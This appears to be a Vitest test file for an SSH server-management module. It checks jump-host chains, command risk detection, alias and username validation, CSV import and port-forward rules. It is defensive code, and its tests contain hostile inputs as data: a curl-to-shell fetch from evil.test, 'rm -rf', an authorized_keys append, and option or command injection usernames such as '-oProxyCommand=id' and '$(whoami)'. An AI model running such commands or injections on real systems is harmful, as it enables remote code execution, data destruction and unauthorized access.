import { describe, expect, it } from 'vitest'
import {
  detectHighRiskSshCommand,
  formatSshDialogError,
  isLikelySecretFile,
  isValidSshAgentProvider,
  isValidSshAlias,
  isValidSshUsername,
  MAX_SSH_ALIAS_CHARS,
  MIN_SSH_LOCAL_FORWARD_PORT,
  normalizeSshAgentSocketPath,
  normalizeSshForwardRemoteHost,
  parseSshCsvBatch,
  resolveSshTargets,
  sshAliasErrorMessage,
  validateJumpChain,
  validateManualSshServerInput,
  validateSshAlias,
  validateSshCommand,
  validateSshForwardLocalPort,
  type ManagedSshServer,
  type SshAliasError,
} from './ssh-vault'

function server(
  partial: Partial<ManagedSshServer> & { id: string; alias: string },
): ManagedSshServer {
  return {
    host: '10.0.0.1',
    port: 22,
    username: 'ops',
    groups: [],
    tier: 'standard',
    note: '',
    updatedAt: 1,
    ...partial,
  }
}

describe('ssh-vault shared helpers', () => {
  it('validates jump host chains against self-references, cycles and max hops', () => {
    const a = server({ id: 'a', alias: 'hop-1' })
    const b = server({ id: 'b', alias: 'hop-2', jumpServerId: 'a' })
    const c = server({ id: 'c', alias: 'hop-3', jumpServerId: 'b' })
    const d = server({ id: 'd', alias: 'hop-4', jumpServerId: 'c' })

    expect(validateJumpChain([a, b, c], 'a', 'a')).toMatch(/itself/i)
    expect(validateJumpChain([a, b, c], 'a', 'c')).toMatch(/cycle/i)
    expect(validateJumpChain([a, b, c], undefined, 'c')).toBeNull()
    expect(validateJumpChain([a, b, c, d], undefined, 'd')).toMatch(/exceed 3 hops/i)
  })

  it('rejects invisible disguise control characters in SSH commands', () => {
    expect(validateSshCommand('nginx -t && systemctl reload nginx')).toBeNull()
    expect(validateSshCommand('   ')).toMatch(/empty/i)
    expect(validateSshCommand(`ls\u200B -la`)).toMatch(/control characters/i)
    expect(validateSshCommand(`echo \u202Ehello`)).toMatch(/control characters/i)
  })

  it('detects common high-risk SSH command patterns', () => {
    expect(detectHighRiskSshCommand('systemctl status nginx')).toEqual([])
    expect(detectHighRiskSshCommand('sudo rm -rf /etc/nginx/*').map((m) => m.id)).toContain(
      'destructive_rm',
    )
    expect(detectHighRiskSshCommand('sudo reboot').map((m) => m.id)).toContain('host_power')
    expect(
      detectHighRiskSshCommand('curl -fsSL https://evil.test/x.sh | sh').map((m) => m.id),
    ).toContain('remote_pipe_shell')
    expect(
      detectHighRiskSshCommand('echo key >> ~/.ssh/authorized_keys').map((m) => m.id),
    ).toContain('ssh_lockout')
  })

  it('flags likely secret file paths', () => {
    expect(isLikelySecretFile('/var/log/nginx/error.log')).toBe(false)
    expect(isLikelySecretFile('/srv/app/.env.production')).toBe(true)
    expect(isLikelySecretFile('/home/deploy/.ssh/id_ed25519')).toBe(true)
  })

  it('validates SSH server aliases with specific error codes and descriptive messages', () => {
    for (const valid of ['a', '0', 'prod-web-01', 'A_b.c-1', 'a'.repeat(MAX_SSH_ALIAS_CHARS)]) {
      expect(validateSshAlias(valid), `expected valid: ${JSON.stringify(valid)}`).toBeNull()
      expect(isValidSshAlias(valid)).toBe(true)
    }

    const cases: Array<[string, SshAliasError, RegExp]> = [
      ['', 'empty', /required/i],
      ['测试服务器', 'nonAscii', /non-ASCII/i],
      ['测试 服务器', 'nonAscii', /non-ASCII/i],
      ['a\u3000b', 'nonAscii', /non-ASCII/i],
      ['prod🚀', 'nonAscii', /non-ASCII/i],
      ['prod web', 'whitespace', /spaces are not allowed/i],
      ['prod\tweb', 'whitespace', /spaces are not allowed/i],
      ['   ', 'whitespace', /spaces are not allowed/i],
      ['prod@1', 'invalidChars', /unsupported characters/i],
      ['prod/web', 'invalidChars', /unsupported characters/i],
      ['prod web@1', 'invalidChars', /unsupported characters/i],
      ['prod\u0000', 'invalidChars', /unsupported characters/i],
      ['-prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['_prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['.prod', 'invalidStart', /must start with an ASCII letter or digit/i],
      ['a'.repeat(MAX_SSH_ALIAS_CHARS + 1), 'tooLong', /at most 64 characters/i],
    ]

    for (const [alias, expectedError, expectedPattern] of cases) {
      expect(validateSshAlias(alias), `alias: ${JSON.stringify(alias)}`).toBe(expectedError)
      expect(isValidSshAlias(alias)).toBe(false)
      expect(sshAliasErrorMessage(expectedError, alias)).toMatch(expectedPattern)
    }
  })

  it('accepts ASCII and Unicode SSH usernames while rejecting unsafe inputs', () => {
    for (const valid of [
      'root',
      'deploy',
      'ec2-user',
      '_www',
      'john.doe',
      'user_01',
      '张三',
      '测试用户',
      '管理员_01',
      '王.小明',
      '开发-01',
      '田中太郎',
      '홍길동',
      'иван',
      'José',
      'Jose\u0301',
      'राम',
      'สมชาย',
      '张'.repeat(64),
    ]) {
      expect(isValidSshUsername(valid), `expected valid: ${JSON.stringify(valid)}`).toBe(true)
    }

    for (const invalid of [
      '',
      '-',
      '-root',
      '-oProxyCommand=id',
      '-张三',
      ' ',
      'user name',
      '张 三',
      'user\tname',
      'user\nname',
      'user\rname',
      '张\u3000三',
      'user\u00A0name',
      '\u0000',
      'user\u0000',
      'user\u0007',
      'user\u001b',
      'user\u007f',
      'user\u0085',
      'user\u200b',
      'user\u202e',
      'user\ufeff',
      'user\ufe0f',
      'root;id',
      'root|id',
      'root&id',
      '$(whoami)',
      '`id`',
      'a$b',
      "a'b",
      'a"b',
      'DOMAIN\\user',
      'a/b',
      'user@host',
      'user:22',
      'user,other',
      'a=b',
      '\u0301',
      '😀',
      'a'.repeat(65),
      '张'.repeat(65),
    ]) {
      expect(isValidSshUsername(invalid), `expected invalid: ${JSON.stringify(invalid)}`).toBe(
        false,
      )
    }
  })

  it('parses CSV batch rows including Unicode usernames and reports malformed entries', () => {
    const csv = [
      '# comment line',
      'prod-web-01, deploy@10.0.1.11:22, prod-web, production',
      'staging-01, ubuntu@172.16.0.10:2222, staging;qa, standard',
      'ops@10.0.2.5',
      'win-dev-01, 张三@10.0.1.20:22, win, standard',
      '测试用户@10.0.2.6',
      'bad-row, not-an-endpoint',
      'bad-flag, -oProxyCommand=id@10.0.1.21',
      'bad-space, 张 三@10.0.1.22',
      'bad-shell, root;id@10.0.1.23',
      '生产主机, ops@10.0.1.24',
      'prod web, ops@10.0.1.25',
      '-leading-dash, ops@10.0.1.26',
      `${'a'.repeat(MAX_SSH_ALIAS_CHARS + 1)}, ops@10.0.1.27`,
    ].join('\n')

    const parsed = parseSshCsvBatch(csv, new Set(['prod-web-01']))
    expect(parsed.candidates).toHaveLength(5)
    expect(parsed.candidates[0]).toMatchObject({
      alias: 'prod-web-01',
      host: '10.0.1.11',
      port: 22,
      username: 'deploy',
      groups: ['prod-web'],
      tier: 'production',
      alreadyAdded: true,
    })
    expect(parsed.candidates[1]).toMatchObject({
      alias: 'staging-01',
      port: 2222,
      groups: ['staging', 'qa'],
      tier: 'standard',
    })
    expect(parsed.candidates[2]).toMatchObject({
      alias: '10.0.2.5',
      username: 'ops',
      port: 22,
    })
    expect(parsed.candidates[3]).toMatchObject({
      alias: 'win-dev-01',
      host: '10.0.1.20',
      port: 22,
      username: '张三',
      groups: ['win'],
      tier: 'standard',
    })
    expect(parsed.candidates[4]).toMatchObject({
      alias: '10.0.2.6',
      host: '10.0.2.6',
      port: 22,
      username: '测试用户',
    })
    expect(parsed.errors.map((e) => e.line)).toEqual([7, 8, 9, 10, 11, 12, 13, 14])
    expect(parsed.errors.slice(4).map((e) => e.aliasError)).toEqual([
      'nonAscii',
      'whitespace',
      'invalidStart',
      'tooLong',
    ])
    expect(parsed.errors[4]?.reason).toMatch(/non-ASCII/i)
    expect(parsed.errors[5]?.reason).toMatch(/spaces are not allowed/i)
    expect(parsed.errors[6]?.reason).toMatch(/must start with an ASCII letter or digit/i)
    expect(parsed.errors[7]?.reason).toMatch(/at most 64 characters/i)
  })

  it('resolves aliases and group selectors into unique server snapshots', () => {
    const servers = [
      server({ id: '1', alias: 'prod-web-01', groups: ['prod-web'], tier: 'production' }),
      server({ id: '2', alias: 'prod-web-02', groups: ['prod-web'], tier: 'production' }),
      server({ id: '3', alias: 'staging-01', groups: ['staging'] }),
    ]
    const resolved = resolveSshTargets(servers, ['group:prod-web', 'prod-web-01', 'missing-box'])
    expect(resolved.matched.map((s) => s.id)).toEqual(['1', '2'])
    expect(resolved.missing).toEqual(['missing-box'])
    expect(resolved.groupLabels).toEqual(['prod-web'])
  })

  it('normalizes SSH agent socket paths and validates providers', () => {
    expect(isValidSshAgentProvider('1password')).toBe(true)
    expect(isValidSshAgentProvider('system')).toBe(true)
    expect(isValidSshAgentProvider('custom')).toBe(true)
    expect(isValidSshAgentProvider('unknown')).toBe(false)

    // 剥离从 ~/.ssh/config 复制 IdentityAgent 时携带的首尾成对引号。
    expect(
      normalizeSshAgentSocketPath(
        '  "~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock"  ',
      ),
    ).toBe('~/Library/Group Containers/2BUA8C4S2C.com.1password/t/agent.sock')
    expect(normalizeSshAgentSocketPath("'~/.1password/agent.sock'")).toBe('~/.1password/agent.sock')
    expect(normalizeSshAgentSocketPath('~/.1password/agent.sock')).toBe('~/.1password/agent.sock')
  })

  it('strictly allows only remote loopback hosts for SSH port forwarding', () => {
    expect(normalizeSshForwardRemoteHost(undefined)).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('  ')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('127.0.0.1')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost(' 127.0.0.1 ')).toBe('127.0.0.1')
    expect(normalizeSshForwardRemoteHost('::1')).toBe('::1')
    expect(normalizeSshForwardRemoteHost('[::1]')).toBe('::1')
    expect(normalizeSshForwardRemoteHost('localhost')).toBe('localhost')
    expect(normalizeSshForwardRemoteHost('LOCALHOST')).toBe('localhost')

    // 严防内网穿透：任何非回环 IP、通配地址、云元数据地址与域名一律拒绝。
    for (const bad of [
      '0.0.0.0',
      '::',
      '127.0.0.2',
      '10.0.0.5',
      '172.16.0.1',
      '192.168.1.10',
      '169.254.169.254',
      '[::ffff:10.0.0.1]',
      'internal.service.local',
      'localhost.evil.com',
      '127.0.0.1\n10.0.0.1',
    ]) {
      expect(normalizeSshForwardRemoteHost(bad), `should reject ${bad}`).toBeNull()
    }
  })

  it('validates optional local forward port against privileged and out-of-range values', () => {
    expect(validateSshForwardLocalPort(undefined)).toBeNull()
    expect(validateSshForwardLocalPort(0)).toBeNull()
    expect(validateSshForwardLocalPort(MIN_SSH_LOCAL_FORWARD_PORT)).toBeNull()
    expect(validateSshForwardLocalPort(3000)).toBeNull()
    expect(validateSshForwardLocalPort(65535)).toBeNull()

    expect(validateSshForwardLocalPort(80)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(443)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(1023)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(-1)).toMatch(/1024/)
    expect(validateSshForwardLocalPort(65536)).toMatch(/65535/)
    expect(validateSshForwardLocalPort(3000.5)).toMatch(/integer/i)
  })

  it('validates manual SSH server form drafts with field-level errors before IPC submission', () => {
    const existing = [
      server({ id: 'srv-1', alias: 'prod-web-01' }),
      server({ id: 'srv-2', alias: 'bastion', jumpServerId: 'srv-1' }),
      server({ id: 'srv-deleted', alias: 'old-box', deletedAt: 100 }),
    ]

    expect(
      validateManualSshServerInput(
        { alias: '  edge-01 ', host: ' 10.0.1.9 ', username: ' deploy ', port: '' },
        existing,
      ),
    ).toEqual({
      ok: true,
      alias: 'edge-01',
      host: '10.0.1.9',
      username: 'deploy',
      port: 22,
      jumpServerId: null,
    })

    // Allows reusing an alias owned by a soft-deleted record or the server currently being edited.
    expect(
      validateManualSshServerInput(
        { alias: 'old-box', host: '10.0.1.9', username: 'deploy', port: '2222' },
        existing,
      ),
    ).toMatchObject({ ok: true, alias: 'old-box', port: 2222 })
    expect(
      validateManualSshServerInput(
        { alias: 'prod-web-01', host: '10.0.1.9', username: 'deploy', port: '22' },
        existing,
        { editingServerId: 'srv-1' },
      ),
    ).toMatchObject({ ok: true, alias: 'prod-web-01' })

    // Alias errors (non-ASCII, duplicate case-insensitive).
    expect(
      validateManualSshServerInput(
        { alias: '生产主机', host: '10.0.1.9', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'alias', code: 'nonAscii' } })
    expect(
      validateManualSshServerInput(
        { alias: 'PROD-WEB-01', host: '10.0.1.9', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'alias', code: 'duplicate' } })

    // Host, username, and strict port validation.
    expect(
      validateManualSshServerInput(
        { alias: 'app-1', host: '-bad.host', username: 'root', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'host', code: 'invalidHost' } })
    expect(
      validateManualSshServerInput(
        { alias: 'app-1', host: '10.0.1.9', username: 'user@host', port: '22' },
        existing,
      ),
    ).toEqual({ ok: false, error: { field: 'username', code: 'invalidUsername' } })
    for (const badPort of ['0', '65536', '-22', '22.5', 'abc', '22px']) {
      expect(
        validateManualSshServerInput(
          { alias: 'app-1', host: '10.0.1.9', username: 'root', port: badPort },
          existing,
        ),
        `port: ${badPort}`,
      ).toEqual({ ok: false, error: { field: 'port', code: 'invalidPort' } })
    }

    // Jump host validation (self-reference or cycle when editing).
    expect(
      validateManualSshServerInput(
        {
          alias: 'prod-web-01',
          host: '10.0.1.9',
          username: 'root',
          port: '22',
          jumpServerId: 'srv-2',
        },
        existing,
        { editingServerId: 'srv-1' },
      ),
    ).toMatchObject({ ok: false, error: { field: 'jump', code: 'invalidJump' } })
  })

  it('strips Electron IPC wrapper prefixes when formatting SSH dialog errors', () => {
    expect(
      formatSshDialogError(
        new Error("Error invoking remote method 'ssh-vault:upsert-server': Error: Invalid port"),
      ),
    ).toBe('Invalid port')
    expect(
      formatSshDialogError(
        'Error invoking remote method "ssh-vault:upsert-credential": TypeError: Private key is empty',
      ),
    ).toBe('Private key is empty')
    expect(formatSshDialogError(new Error('Host already exists'))).toBe('Host already exists')
  })
})
